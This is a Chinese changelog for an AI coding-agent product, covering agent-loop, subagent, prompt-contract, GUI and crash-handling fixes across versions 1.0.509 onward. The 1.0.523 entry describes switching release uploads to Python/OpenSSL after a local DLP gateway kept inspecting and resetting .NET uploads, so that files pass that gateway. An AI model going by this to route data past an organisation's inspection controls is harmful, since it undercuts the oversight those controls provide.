- **0 匹配提示附「可直接使用的 old_str」代码块**：让模型逐字复制真实内容，避免凭记忆反复重写（2026-10-29 会话中同一段 3 行内容连错 3 次）。
- **修复整行匹配尾换行重复**：old_str 以换行结尾时，替换区间连带吞掉原行尾 EOL，不再凭空多出空行。
- **run_command 解包自嵌套 PowerShell**：识别 `pwsh -NoProfile -Command '…'` 这类本 shell 套本 shell 的调用，直接执行内层脚本，避免外层先展开内层双引号里的 `$变量` 导致脚本被掏空（实证 `$null/$errors/$tokens/$?` 全变空串、ParserError）。仅在程序名相同、参数仅含无副作用开关、脚本为单个完整引号包裹时解包。提示词与工具说明同步补充「不要嵌套、字面 `$` 用单引号」。
- **目标门不再误判总结为放弃**：回复含 summary 标签或明确完成信号时跳过「无法完成」检测，避免总结里讨论某个子任务失败被提前判定为 Impossible。

## [1.0.523] — 2026-10-29

发布工具链加固：`scripts/publish.ps1` 的附件上传主路径改为 Python/OpenSSL，内置 .NET 仅作备用；同时清理仓库内已被取代的脚本与历史注释噪声。

验证：`scripts/publish.ps1 -Version 1.0.523` 全流程通过（fmt / clippy / workspace 测试 + 强制重建 CLI / GUI / NSIS + 上传）。

### 改进

- **附件上传主路径改为 Python/OpenSSL**（`scripts/publish.ps1`）：本机 ADAS/DLP 网关会对 .NET/Schannel 的大文件上传做深度检测并成串重置连接（`Error while copying content to a stream` / `SEC_E_MESSAGE_ALTERED`，限速 400KB/s 同样连败），而 Python `requests` 走 OpenSSL 第 3~4 次即可传完。现由 `Send-AssetViaPython` 先传，缺 Python / 缺 `requests` 或多次失败时才退到内置 .NET。
- **4xx 直接中止**：token 无效、release id 错误、同名资产已存在这类错误换上传实现也无意义，不再浪费一轮 .NET 重试。
- **`.NET` 备用路径重试降为 3 次**：实测该网关失败是成串的，熬到第 6 次只是白等几十秒；失败后提示用 `-LimitRateKB 400` 限速重跑（幂等，只补缺的附件）。
- **修复 Python stdout 污染返回值**（`Send-AssetViaPython`）：子进程日志此前混进函数返回值，调用方 `switch` 会把每条日志当成一次上传结果，表现为「连打两条上传失败、随后紧跟成功」。现统一转投宿主控制台。
- **清理**：移除已被 `publish.ps1` 取代的 `scripts/release.ps1`；删除 `.trae` 规格草稿、历史 patch 等无用文件并补全 `.gitignore`；精简只描述历史流水账的注释。

## [1.0.522] — 2026-10-28

修复多轮会话中 Mission 目标停留在首轮任务、导致模型反复输出「使命提醒指向旧任务（早已完成），当前实际工作是……」的问题。

验证：`cargo test -p sinocode-core --lib` 2279 通过 / 0 失败；`cargo check -p sinocode-cli --bins` 通过；修改文件 `rustfmt --check` 通过。

### 修复

- **Mission 目标改为跟随当前任务，而非会话首条消息**（`agent/run_loop.rs` / `mission.rs`）：旧实现仅在会话首次 `run` 时用首条用户消息创建 Mission，之后永不更新；`step_prompt` 每轮、每迭代都注入该 objective。首轮任务完成并提交后，后续每个新任务仍会看到首轮的「当前任务目标」提醒，模型被迫反复解释旧任务与当前工作无关，无法专注新任务。
- **新增 `mission::start_task()`**：新任务到达时替换 objective，并清空上一个任务的 checkpoint / long_horizon_intent / 阻塞原因，状态重置为 Active；`mission::ensure_active()` 供纯「继续」轮次保留目标并重新激活。
- **每个用户轮次同步 Mission**（`AgentLoop::sync_mission_for_turn`）：新任务替换目标，纯「继续」保留当前目标；目标截断口径与 `task_goal` 一致（600 字符）。
- **提醒文案改为当前任务语义**：`[使命提醒] 当前任务目标` → `[当前任务提醒] 本轮要完成的任务目标（以用户最新指令为准）`，避免模型把 Mission 理解成贯穿整个会话、不可更改的长期使命。
- **回归测试**：`test_start_task_replaces_stale_objective`、`test_start_task_same_objective_keeps_checkpoints`、`test_ensure_active_reactivates_completed_mission`、`test_sync_mission_for_turn_tracks_current_task`，直接断言新任务替换后提醒中不得再出现旧任务内容。

## [1.0.521] — 2026-10-28

修复聊天框右上角「对话历史」下拉无法显示最近同项目对话历史的问题。

全量门禁：`cargo test --workspace --lib --bins` 通过（core 2275 / cli 629 / server 321 / plugins 253 等，0 failed）；`cargo clippy --workspace --all-targets` 零 error；GUI `tsc --noEmit` 零错误；文件体积棘轮通过（505 文件）。

### 修复

- **`list_sessions` 项目根解析改走权威来源**（`gui/src-tauri/src/commands/session.rs`）：此前直接读 `state.project_root` 并只判 `is_empty()`，但该字段初始化为占位值 `"."`（非空串），经 `normalize_project_root` 解析成 GUI 进程当前工作目录（安装目录）而非真实项目 —— 于是应用启动/尚未切项目时点历史下拉，`list_by_project` 拿错的项目根去查，查不到本项目任何会话，表现为"看不到最近的同项目对话历史"。现统一复用 `get_project_root`（占位值时回退到 `config.general.project_root`），与工具/executor 的权威根保持一致。
- **对话历史下拉每次展开重新拉取**（`gui/src/components/ChatPanel.tsx`）：旧逻辑只在首次展开时加载一次，切项目/新对话后再展开仍显示旧集合（或启动时 project_root 未就绪导致的空列表），把"最近历史"永久卡死。

## [1.0.520] — 2026-10-28

对标 ZCode 的系统提示词补强（P1+P2）：补齐交互契约与运行态信息，按真实工具表裁剪条件段落，把全部段落集中管理并加回归锁定。

全量门禁：`cargo test --workspace --lib --bins` 通过（core 2275 / cli 629 / server 321 / plugins 253 等，0 failed）；`cargo clippy --workspace --all-targets` 零 error；GUI `tsc --noEmit` 零错误；文件体积棘轮通过（505 文件）。

### 优化（系统提示词）

- **主提示词补齐 ZCode 交互契约**（`context/prompt_sections.rs`）：最终消息必须自成完整答复、任务明确时不讨确认、工具被拒视为否决不原样重试、删改前先看目标、外部发布内容可能被索引、压缩后继续不必提前收尾、禁止编造 URL/路径、注释只写非显然约束、使用用户语言且不输出 emoji。
- **项目指令优先级声明**：项目约定优先于通用行为约定，但安全与如实汇报不可被覆盖。
- **子代理输出纪律**（`subagent/impl_prompt.rs`）：最终回复写全调用方所需信息（结论/绝对路径/文件:行/证据），不创建报告类 `.md`，不复述文件内容，不使用 emoji。
- **长期记忆写入契约**（Tier2，仅接入持久化存储时注入）：明确三种写入场景、一次一条自包含、不写临时状态/文件内容/凭据、写入前 `memory_search` 查重、过时记忆以现状为准。
- **Git 快照**（Tier3，每用户轮次采集一次）：直接给出分支、脏净与最近 5 条提交，减少 `git status` 往返，避免模型凭训练记忆臆造仓库状态。
- **GUI 呈现能力段**（Tier2，`config.gui_surface`）：说明 Markdown/GFM 表格/任务列表/代码高亮/mermaid 渲染，避免为终端做 ASCII 排版；CLI 不注入。
- **计划模式说明**（Tier3）：只读工具照常执行、变更类操作只记录为计划步骤、计划需写清文件与验证方式、输出后停下等确认。
- **子代理并行段按真实工具表裁剪**：`PromptBuilder` 接收活跃工具 + 延迟池名单，`run_subagents_parallel` 不存在时不注入该段，避免教模型调用不存在的工具。
- **Skills 清单预算**（`plugins/runtime.rs`）：单条描述截 250 字符、整段限 20k 字符，超限三级降级（完整元数据 → 描述首句 → 纯名称并按预算截断），技能再多也不会挤掉行为规则。
- **压缩摘要提示词补强**：要求逐字保留安全相关指令、逐字引用最近一次明确的用户请求、信息缺失写「not specified」不得编造；`REMINDER`（只输出结构化摘要、禁止调用工具）固定为提示词最后一句，位于追加指令之后。

### 修复

- **Plan Mode 只读批次被误拦**（`agent/step_decide.rs`）：此前计划模式下所有工具调用都被记录为计划步骤、一律不执行，模型只能凭猜测出计划；现只读白名单（读文件/搜索/目录/联网检索/记忆与会话检索/工具检索）整批照常执行，批次中含任一变更类调用则整批记录、不执行，避免半个批次已落地导致计划与实际状态错位。

### 重构 / 文档 / 测试

- 全部成段文案集中到 `context/prompt_sections.rs`，构建代码只负责选择与分层；迁移后逐段校验与原文**字节一致**（Tier1 前缀缓存不受影响）。
- 新增 `docs/system-prompt-contract.md`：装配顺序、三层段落清单与触发条件、8 条不变式、修改流程与回归用例索引。
- 新增提示词轨迹回归 `agent/tests/prompt_trajectory.rs`：三层装配与 `sinocode_dynamic` 标记、Tier1 跨轮字节稳定、条件段落不串层、Git 快照/压缩提示只在 Tier3、子代理段跟随工具表收缩。
- 其余新增回归：子代理段 gating、记忆契约与 GUI/计划模式注入、Git 快照采集与仓库外降级、Skills 预算三级降级、子代理输出纪律。

## [1.0.519] — 2026-10-28

任务进度提示条可读性微调（纯 GUI 前端）：步骤文字显示区加宽 60px。

### 优化（GUI）

- **步骤文字截断上限 +60px**（`gui/src/components/Toast.tsx` `TaskProgressCard`）：latestStep 显示区 `max-w-[200px]` → `max-w-[260px]`，可多显示约 10 个英文字符或 5 个汉字，与 v1.0.518 卡片加宽的 60px 对应，长步骤名不再过早省略。验证：`tsc --noEmit` 通过；`Toast.test.tsx` 19/19。

## [1.0.518] — 2026-10-28

子代理批次结果保留修复（会话实证：两批探查子代理分别因父代理推理 403 崩溃与收尾等待 600s 上限被放弃，聚合结果随接收端销毁丢失、子代理白跑）+ GUI 菜单层叠修复与任务进度提示条微调 + Tauri 依赖对齐。

全量门禁：`cargo test --workspace --lib --bins` 通过（0 failed / 0 error，core 新增 2 个回归测试）；`cargo clippy --workspace --all-targets` 零 error；GUI `vitest` 419 通过 / 1 跳过；`tsc --noEmit` 零错误。

### 修复（可靠性）

- **子代理批次结果不再因「收尾放弃」而丢失**（`crates/sinocode-core/src/async_tool.rs` / `agent/run_loop.rs`）：收尾等待上限此前写死 `min(剩余预算, 600s)`，与 v1.0.476 把批次 `max_wait` 提到 1800s 脱节——长批次必然在 600s 被「任务已收尾」收口放弃；改为尊重任务自身声明的 `max_wait`（新增 `blocking_max_remaining()` 取阻塞任务最长剩余时间，仍受回合预算封顶），deadline 到期仍由 `wait_settle` 以友好文案回收。
- **放弃路径的僵尸收集器**：`abandon_all` 此前把仍在飞任务的 oneshot 接收端直接丢弃，底层批次 future 是 detach 的会继续跑到完、完成时 `tx.send` 失败被静默吞掉；现对未完成任务挂 detached 收集器，聚合结果最终到达时写入工具结果库，`read_tool_result(批次id)` 之后仍可取回真实结论。
- **放弃文案补「结果可取回、勿整批重派」**：对齐 `drain_expired` 已有口径，避免 v1.0.476 记录过的「模型把放弃理解为结论已丢而整批重派」循环。

### 修复（GUI）

- **右上角菜单提到 toast 上层**：任务进度 toast 下移后遮挡「工具 / 帮助 / 会话历史」下拉的显示（同为 `z-50` 且 toast 在 DOM 更靠后）；三个下拉菜单提升至 `z-[60]`。
- **任务进度提示条微调**：宽度 `max-w-md`(448px) → `max-w-[508px]`（+60px，可多显示约 6 个字符）；右侧边缘右移 8px（`right-4` → `right-[8px]`）。

### 依赖

- **升级 Tauri 至 2.12 线**（`gui/package.json` / `gui/src-tauri/Cargo.toml`）：`@tauri-apps/*` 与 tauri-plugin 系列对齐到 2.12，同步 `Cargo.lock` 与 `gen/schemas`，修复打包失败。

## [1.0.517] — 2026-10-28

右上角任务进度提示条的精简与位置调整（纯 GUI 前端）。

### 优化（GUI）

- **右上角任务进度提示条精简**（`gui/src/components/Toast.tsx` `TaskProgressCard`）：去掉可见的「任务进度」四字（保留 `aria-label` 供无障碍读取），进度计数由「N/M 步已完成」精简为「N/M」，非运行态不再显示「已结束」（仅运行态显示「执行中」）；卡片整体下移一档（`mt-12`），使顶边与聊天内容显示框上边缘对齐、不再压住会话标签区。同步 `Toast.test.tsx` 断言。

## [1.0.516] — 2026-10-28

针对 microcompact（微压缩）截断标记的「字符/字节」措辞错置做数据正确性修复：截断产物里的省略量与保留量本是以字节计的，标记却写成「N 字符」，在中文等多字节工具输出下会让 LLM 系统性高估实际保留的上下文（约 3 倍）。

全量门禁：`cargo test --workspace` 全绿（0 failed / 0 error）；`cargo test -p sinocode-core` lib 2253 / integration 59 / cli 13 / subagent_fork 5 通过；新增回归测试 `test_soft_hard_microcompact_markers_are_worded_bytes`（中文内容下省略量 = 被删字节数、保留头/尾各 < 1536 字节，且措辞为「字节」）锁定修复。

### 修复

- **microcompact 截断标记的「字符」误标（数据正确性）**：`soft_trim_tool_output` / `hard_truncate_tool_output`（`crates/sinocode-core/src/context/compaction.rs`）中，`truncated` 省略量与 `MICROCOMPACT_SOFT_HEAD` 保留量均为 `content.len()` / `content_char_boundary()` 产出的**字节**数（`content_char_boundary` 文档与实现均返回字节偏移），但标记文案写作「中间 N 字符已省略，保留头尾各 M 字符」「中间 N 字符因紧急压缩被截断」。对中文工具输出（3 字节/字符），LLM 会被告知"保留 1536 字符"而实际仅 ~512 字符存活，据此做出错误的重读 / 推理决策。现统一改为「字节」措辞。
- **同步幂等标记常量**（`crates/sinocode-core/src/context/mod.rs`）：`SOFT_TRIMMED_MARKER` / `HARD_TRIMMED_MARKER` 是「已压缩产物字节冻结」的识别依据，必须与新标记串同源；常量与 `MICROCOMPACT_SOFT_HEAD` 的 doc 注释一并改为「字节」，确保既有幂等冻结测试不破、前缀缓存不被逐轮击穿。

## [1.0.515] — 2026-10-27

排查最近 5 个真实会话（2,088 次工具调用 / 20 次失败，1.0%）并逐条归因：11 次 search_files 幻觉路径属模型侧（教学报错已可一轮自愈），其余 9 次中 6 类为代码缺陷已修；另对「子代理未达预期」定位到预算闸门语义错位这一主因。

全量门禁：`cargo test --workspace --lib --bins` 3,790 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；GUI `vitest` 417 通过 / 1 跳过；`tsc --noEmit` 零错误。

### 修复

- **Windows 下 PowerShell 合法命令被当危险命令拦截**：危险判定此前固定按 POSIX sh 语义，`git commit -m "…`n`n- …"` 中的反引号转义在 Windows 被 `!is_ps && contains('`')` 硬拦，模型被迫改用 `-F` 文件变通。新增 `dangerous_command_reason_for_shell(command, powershell)`，平台入口按 `cfg!(windows)` 走 PowerShell 语义（反引号视为转义），`$()` 子表达式仍递归检查；POSIX 严格语义与 `is_dangerous_command` 保持不变。
- **子代理预算闸门语义错位（未达预期主因）**：闸门此前用「累计输入+输出」对比 `max_tokens`（窗口 90%）。实测 4 个 Explore 子代理在第 6~7 轮就报「达到 Token 预算上限 450k」并交半成品，而每次迭代输入约 6 万、真实上下文峰值不足 90k。现改为以最近一次请求实际送入的上下文（`billable_input + completion`）判定与触发收尾提醒，累计值仅用于用量报表；子代理可正常跑满迭代数。
- **子代理任务缺 `prompt` 整批失败**：模型给出 `{brief, area, type}` 时 `brief` 已写满完整指令，却因别名表只把它映射为 description 而报「缺少必需参数 prompt」。现允许 `brief` 兜底为 prompt（`description` 属短标签不充作指令），`area` 归入标签字段；扁平派发形态同步支持。
- **并发槽位为 0 时的秒拒文案无可执行信息**：改为说明「上一批仍在后台运行、结果不会丢」，并给出 `read_tool_result(call_id)` 取回 / 并入下一批两条出路。
- **search_tools 把内置工具名当 MCP 服务器**：`server=run_subagents_parallel` 得到「目录中没有该服务器」+ 无信息量建议。现命中内置工具时直接返回成功并说明「无需检索、直接调用」；未命中时列出可用服务器并引导改用 `query`。
- **list_directory 失败报错不含请求路径**：`无法访问路径: 文件或目录不存在` 无法自检是哪条路径错了，现回显完整解析路径。
- **上下文工具结果预算截断的 usize 下溢（R-BUG-037）**：极小 `max_result_bytes` 下截断后仅剩标记文本、长度可大于原文，`total_truncated += original_len - truncated.len()` 会下溢（debug panic / release wrap）；改用 `saturating_sub`。

### 修复（GUI）

- **运行中切换标签后「插话」投递到错误会话**：`handleInterject` 用 `activeSessionId`（当前查看的标签）作为目标，但 Agent 运行时 `switch_session` 会被拒绝、仍在原会话执行，插话因此进入另一会话队列，表现为「点了插话没反应」。改为优先取 `runningSessionIdRef`（正在运行任务所属会话）。
- **右上角任务进度卡片**：新增「最新已完成条目」展示并压缩内边距，避免整份清单撑满提示区。
- **工具菜单**：菜单项图标改为可选，去掉「工具」按钮的 `FiTool` 图标以精简标题栏。

### 新增

- 回归测试 5 项：PowerShell 反引号放行 / POSIX 仍拦截 / `$()` 内破坏命令仍拦（3 项合并用例）、`brief` 兜底为 prompt（1 项）、上下文预算极小值不下溢（1 项）。
- `gui/src/components/ChatPanel.steer.test.tsx`：覆盖「运行中切换标签后插话目标会话」的回归用例。

## [1.0.513] — 2026-10-27

> **重打包说明**：本版无功能变更，按需求以 v1.0.512 的源码重新构建并发布，用于替换上一轮产物。安装包与 CLI zip 均由当次 `npm run build` 的新鲜前端产物打包，版本号在 Cargo.toml / tauri.conf.json / package.json / README 中保持单一来源同步。

功能清单与 v1.0.512 相同：右上角任务进度、帮助 → 提示记录、独立「工具」菜单（仪表盘首项、设置末项）及其快捷键；并保留 `Ctrl+Shift+E` / `Ctrl+Shift+G` 指向工具 Tab 的修复与仪表盘/Diff 查看器自动收起行为。

全量门禁：`cargo clippy --workspace --all-targets` 零 error；`cargo test --workspace --lib --bins` 通过；GUI `vitest` 与 `tsc --noEmit` 通过。

## [1.0.512] — 2026-10-27

> **补发说明**：v1.0.511 的 NSIS/CLI 产物在 GUI 改动落盘前就已完成前端构建（`gui/dist` 12:09:47，而 `TitleBar.tsx` 等文件 12:13–12:17 仍在修改），发布包实际不含本版功能。v1.0.512 以最终源码强制重建后重新发布，功能代码与 v1.0.511 的 tag 一致。

本版把任务进度并入右上角提示区，新增可回溯的「提示记录」面板，并把不常用工具收进独立的「工具」菜单，精简标题栏。

全量门禁：GUI `vitest` 416 通过 / 1 跳过；`tsc --noEmit` 零错误；`cargo clippy --workspace --all-targets` 零 error；`cargo test --workspace --lib --bins` 通过。

### 新增

- **右上角任务进度**：`todo_write` 同步出的任务步骤（`task_steps`）现在也展示在 toast 区域。卡片显示「已完成/总数」、执行中/已结束状态，以及当前已完成条目；可手动隐藏，进度再次变化时自动恢复。未完成条目仍在聊天面板的任务进度条中展开查看，避免右上角被整份清单撑满。
- **帮助 → 提示记录**：以列表形式在编辑器区域展示应用启动以来的全部 toast（时间、类型、内容，最新一条在最上面），支持按成功/错误/警告/信息筛选与一键清空。历史存于模块级 store，提示本身消失后仍然保留。
- **工具菜单**：新增与「帮助」并列的「工具」菜单，顺序为：仪表盘（首项）｜会话历史、插件管理、持久化记忆、Git 面板、子智能体视图、任务图、检查点 & Diff 查看器｜设置（末项，分隔线隔开）。标题栏移除上述工具按钮，仅保留文件树、AI 面板、纯交互模式与设置按钮。
- **工具菜单快捷键**：`Ctrl+Shift+E` 会话历史、`Ctrl+Shift+X` 插件管理、`Ctrl+Shift+Y` 持久化记忆、`Ctrl+Shift+G` Git 面板、`Ctrl+Shift+A` 子智能体视图、`Ctrl+Shift+T` 任务图、`Ctrl+Shift+K` 检查点 & Diff、`Ctrl+Shift+H` 提示记录、`Ctrl+Shift+D` 仪表盘、`Ctrl+,` 设置；菜单项内直接标注快捷键，命令面板同步更新。

### 修复

- **快捷键指向已废弃的右侧面板**：`Ctrl+Shift+E` / `Ctrl+Shift+G` 仍调用旧的 `handleToggleRightPanel`，而这些面板早已迁入编辑器 Tab，按下后没有任何可见反应。现统一改走工具 Tab 入口。
- **仪表盘/Diff 查看器遮挡工具 Tab**：仪表盘或 Diff 查看器可见时打开工具 Tab，新 Tab 虽已创建但被覆盖层挡住。现在打开工具 Tab 会自动关闭这两者，菜单与快捷键「点了就有反应」。
- **标题栏激活态广播成为死代码**：工具按钮移入菜单后不再需要 `active-tool-tab-change` 事件，移除对应广播，减少每次切换 Tab 的无谓 DOM 事件。

## [1.0.511] — 2026-10-27

排查 2026-10-27 10:17 会话中 3 次工具调用失败（search_files 幻觉路径 ×2、write_file/todo_write 缺参各 1）。两次幻觉路径均凭报错自带的纠错建议一轮自愈（`deepest_existing_ancestor` 锚点正确且跨平台安全），真正的问题是**展示层**把教学报错截断在路径中间造成误导，以及 write_file 缺参文案缺少教学提示。同版接入 TUI 子代理并行派发（此前 TUI 命中执行器「未初始化」存根，`run_subagents_parallel` 从未真正派发）。

全量门禁：`cargo test --workspace --lib --bins` 3,787 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；改动文件 rustfmt 干净。

### 修复

- **工具失败报错截断在路径中间造成误导**：`ToolCallFinished` 事件的 `error_message` 被 `chars().take(200)` 硬截断，search_files 教学报错（391 字节）的截断点恰好落在锚点路径 `'D:\develop\sinocode\crates'` 中间，前端卡片与会话落盘显示成「…查看最近的存在目录 'D:\develop\sinocode\」（引号未闭合、路径半截），被误读为「锚点路径写死了盘符/算错了」。新增 `agent::truncate_error_message`（按字符计、多字节安全、超限追加「…(已截断)」标记、不把反斜杠留在末尾），统一替换 state_machine / tool_execution / impl_finalize 三处同款硬截断。模型侧 `tool_result` 始终收到全文，不受影响。
- **write_file 缺 content 的裸 schema 文案**：模型只传 `{"file_path", "intent"}` 时仅回 `"content" is a required property` 一行。`arg_shape_hint` 补 write_file 分支：正确形态示例 + 点破 `intent` 是模型习惯性附带、任何工具 schema 都未定义的自由字段（JSON Schema 默认放行多余字段，会被忽略）+ 局部修改引导改用 edit_file（对标 todo_write 教学文案一轮自愈的实测口径）。

### 新增

- **TUI 子代理并行派发**：新增 `tui/subagent.rs`（`new_manager` 对齐 REPL 口径，批次进度/step 回调落 tracing；`run_parallel` 拦截点：解析 tasks → 组装 SubagentConfig → `execute_parallel` 阻塞 → 聚合回工具结果）。`App::new` 用 `registry().get()` 把延迟注册的 `run_subagents_parallel` 补进 TUI 模型工具清单（TUI 无延迟工具索引，否则模型看不到、派不出子代理）；`run_agent_loop` 拦截 `run_subagents_parallel` 改走 `SubagentManager`；`main.rs` TUI 分支 `register_subagent_tools()`。
- 新增 5 项回归测试：`truncate_error_message` 截断留痕/恰好上限原样通过/截断点不停在反斜杠上/多字节安全（4 项）、write_file 缺 content 教学文案（1 项）。

## [1.0.510] — 2026-10-27

排查 1.0.506 在工作中的一次静默闪退：看门狗留下 `WATCHDOG_EXIT exit_code=0xC0000374 label=unknown uptime_s=12949`，但 crash.log 无 `NATIVE_CRASH`、无 `PANIC`、无 `EXIT`，WER 也没有 Application Error 记录，现场为零。

本版补齐 fail-fast 崩溃的取证链路，并修掉审计中发现的一处悬垂指针。

同时按第三轮代码审查报告（范围 `v1.0.509..e814ffa9`，46 个变更文件、4 项发现）审查上轮未覆盖的模块：MCP stdio 诊断、会话持久化读失败、更新器临时文件、CLI 通知截断。

全量门禁：`cargo test --workspace --lib --bins` 3,779 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；改动文件 rustfmt 干净；GUI `tsc --noEmit` 零错误。

### 修复

- **堆损坏闪退拿不到现场**：`0xC0000374`（STATUS_HEAP_CORRUPTION）是 fail-fast，**不会**调用 `SetUnhandledExceptionFilter`，本机实测也不进 WER——原有 UEF 通道结构上永远抓不到它，这正是 1.0.506 那次闪退毫无记录的原因。现在额外注册向量化异常处理器（VEH），对 `0xC0000374` / `0xC0000409` / `0xC0000602` 先写 `NATIVE_FAILFAST hit` 行，再落**全内存** minidump（`failfast-*.dmp`，含完整内存、句柄、已卸载模块），保留最近 3 份；用 `AtomicBool` 保证堆已损坏时只有一个线程落盘。实测在 VEH 内调用 `MiniDumpWriteDump` 可成功写出完整快照。
- **看门狗把堆损坏标成 `unknown`**：`exit_code_label` 补上 `0xC000_0374 → heap_corruption`、`0xC000_0602 → fail_fast_exception`。
- **配置重载回调裸指针悬垂（潜在堆破坏）**：`notify_config_reloaded` 原先在锁内取 `Vec<Box<dyn Fn>>` 元素的裸指针、解锁后再解引用调用；期间若有新监听器注册导致 Vec 扩容，指针立即悬空，属于释放后使用。改为持锁克隆 `Arc` 快照、解锁后遍历快照调用，回调对象在调用期间保证存活。
- **MCP stderr 非 UTF-8 整块丢失**：stdio 传输用 `String::from_utf8` 严格解码 stderr 行，Windows 控制台（GBK）或服务端乱码字节会让整行落进 `Err` 分支被丢弃，诊断缓冲里只剩空行。改用 `from_utf8_lossy`：非法字节替换为 U+FFFD，可读部分完整保留。
- **`early_responses` 无上限常驻内存**：MCP 并发调用共享 stdout，被别的请求「代读」的响应按 id 暂存；已超时/被放弃的请求不会再来取回，条目随 `McpServer` 生命周期常驻（单条可能是大体积工具结果）。现在暂存数达 64 时回收已不在 `pending_requests` 中的孤儿条目。
- **会话文件读取失败被当作「无既有会话」**：`/save` 与交互模式退出自动保存此前用 `store.load` 取既有数据，`Err` 时回退成新建 `SessionData`，随后整文件覆盖——读到损坏 JSON、权限异常时会直接抹掉原会话。新增 `SessionStore::load_existing`（文件不存在返回 `Ok(None)`，存在但读失败返回 `Err`），调用方在 `Err` 时中止保存并提示，不再覆盖。
- **更新器临时文件名未过滤版本号**：下载临时路径拼接 `version` 原串，含 `..`、路径分隔符的版本号可让临时文件落到目标目录之外。新增 `sanitize_version_for_filename` 只保留 ASCII 字母数字与 `.` `-` `_`，空串或全点回退 `unknown`。
- **任务通知摘要按字节切片 panic（范围外发现）**：`notify_task_completed` / `notify_task_failed` 用 `&text[..500]` 截断结果与错误信息，中文/emoji 跨过 500 字节边界即 panic（`byte index 500 is not a char boundary`）；邮件通知路径几乎必然处理中文。改为按 `is_char_boundary` 回退到最近边界的 `truncate_for_notification`。
- **截止已过 + 自动分批时静默丢槽位（门禁暴露）**：`execute_parallel_inner_scoped` 先 `drain(..take)` 取出本批 chunk，再判断「总预算已耗尽」；此时候选只剩 `rest` 被收口为失败，chunk 被直接丢弃，返回值短于任务数（并发槽位低于任务数时必现）。父层按索引对账会把缺失槽位当成已完成、不再收口。现在把截止判断前置到取 chunk 之前，剩余任务（含本批）统一收口为失败。

### 新增

- **心跳记录进程自身内存**：`HEARTBEAT` 行增加 `priv_mb`（私有提交）与 `ws_mb`（工作集），用于识别长期运行中的堆膨胀——堆损坏往往发生在持续增长的堆上，系统级水位看不出是谁在涨。
- 新增 4 项回归测试：任务通知多字节截断（中文不 panic、截断点落在字符边界，2 项）、`sanitize_version_for_filename` 的路径分隔符/空值语义（1 项）、截止已过 + 自动分批仍按槽位返回（1 项）。
- 原生崩溃模块注释补充两条通道的分工与实测依据，以及 `MinidumpExceptionInformation` 必须 `packed(4)` 的原因说明。

## [1.0.509] — 2026-10-27

按第二轮代码审查报告（范围 `v1.0.506..0ca24738`，68 个变更文件、12 项发现）审查上一轮未覆盖的模块：任务事件流、会话持久化、模型供应商 SSE、CLI 交互、工具执行、GUI 会话切换。

全量门禁：`cargo test --workspace --lib --bins` 3,775 通过 / 0 失败 / 1 忽略；`cargo clippy --workspace --all-targets` 零 error；改动文件 rustfmt 干净；GUI `tsc --noEmit` 零错误。

### 修复

- **任务事件 seq 分配与入队非原子（丢失待落盘事件）**：`TaskEventSink::emit` 先在 `next_seq` 锁内取号、再取 `pending` 队列锁入队，两把锁之间并发时高 seq 可能先入队、低 seq 后入队，顺序写者看到乱序即跳过，事件静默丢失。现在同一把 `pending` 锁内完成取号与入队，队列顺序与 seq 严格一致。
- **`Completing` 迁移丢弃收尾消息**：`settle_completing` 与 `Completing` 状态此前不带 `message`，父任务收尾时模型给出的结论文案在落盘时消失；同时重启恢复路径把 `Completing` 重新判定时无法覆盖旧终态。现在 `TaskState::Completing { outcome_status, message }` 携带消息并按引用 clone 取用，允许 `Completing → Completing` 覆盖（重启时 Aborted 覆盖占位的 Completed）。
- **会话镜像尾部半行被当作有效数据**：进程在追加写到一半时退出会留下半行，重载时 `MirrorState` 从半行解析出残缺条目，增量回放把后面的记录全部跳过。现在检测到 `truncated_tail_bytes > 0` 直接返回默认状态，触发整文件重写。
- **会话镜像 `meta` 携带任务事件与上下文快照（文件膨胀）**：`meta_value` 之前把整份 `task_events` / `context_snapshot` 写进 meta 行，事件一多 meta 单行达数百 KB，每次追加都重写整行。现在 meta 只保留元数据，两项大字段不进镜像。
- **`--resume` 不恢复上下文快照**：CLI 从会话文件重建 AgentLoop 后没有注入 `context_snapshot`，压缩摘要与分层摘要树全部丢失。现在 `from_data` 取快照并在引擎创建后 `restore_from_context_snapshot`。
- **SSE 单次 poll 上限判断在事件解析之后（丢块）**：wenxin / anthropic / bedrock 三处把「单次读取已达上限」的判断放在 `extract_sse_event` 之后，缓冲区里恰好还有完整事件时被直接丢弃。现在先提取已有事件再判断上限。
- **400 错误无条件禁用 `stream_options`**：openai 供应商任何 400 都会剥掉 `stream_options` 并停用该能力，鉴权/参数类 400 也被误判。现在仅当请求体确实带 `stream_options` 且返回 400 时才去参数重试，且只有重试成功才置 `stream_options_ok = false`；同时 `base_url` 统一 `trim_end_matches('/')` 避免双斜杠。
- **重试循环末次多睡一轮**：`transport.rs` 在最后一次尝试失败后仍 `sleep` 再退出，最坏多等一个退避周期。改为 `attempt < max_retries` 才等待。
- **failover 仅识别 model-unsupported 错误**：多供应商 `chat_stream` 只有「模型不支持」才切换，限流/上下文超限等本可切换的错误被直接抛给用户。现在按 `classify_failover_error_message` 判定，并把 `prompt is too long` / `prompt too long` 加入上下文超限标记。
- **`--mode rpc` abort 取消全部轮次**：RPC 的取消令牌是单个共享 token，abort 会连带取消后续轮次。现在每轮持有子 token，abort 只取消当前轮。
- **Ctrl+C 丢弃 AgentLoop 状态**：交互模式取消时直接丢弃 `agent_fut`，已产生的工具结果与消息不回填。现在 pin 住 future，`select!` 中取消 token 后仍继续驱动 future 至收尾。
- **`/clear` 只清显示不清引擎**：清屏后 `agent_loop` 内消息、上下文快照、计划步骤仍在，下一轮把历史继续带回模型。现在三处一并清空。
- **`/resume` 复用旧 AgentLoop**：切换会话时未先置空 `agent_loop` / `task_event_host`，旧引擎的落盘回调仍指向旧会话。现在先解绑再重建，并从 `data.context_snapshot` 恢复。
- **`/save` 绕过会话存储**：手工拼 `SessionData` 落盘会丢掉 `created_at` / `config` / `snapshots` / `task_events` / `project_root`，且不更新当前会话 id，后续自动保存又写回旧文件。新增 `build_session_data` 复用同 ID 记录，`/save` 走 `store.load` + `save_data` 并回填 `session_id`。
- **会话 ID 前缀按字节截断 panic**：`&meta.id[..8]` 在会话标题含中文时可能切在多字节字符中间。改用 `chars().take(8)`。
- **`/help` 消息计数下溢**：`usize` 减法在消息数少于系统消息 + 近期消息时 panic，改为 `saturating_sub`。
- **provider 确认提示卡死**：确认交互用了 `read_line` 之外的读取方式导致等待不到输入，改回 `read_line` 并清理多余 import。
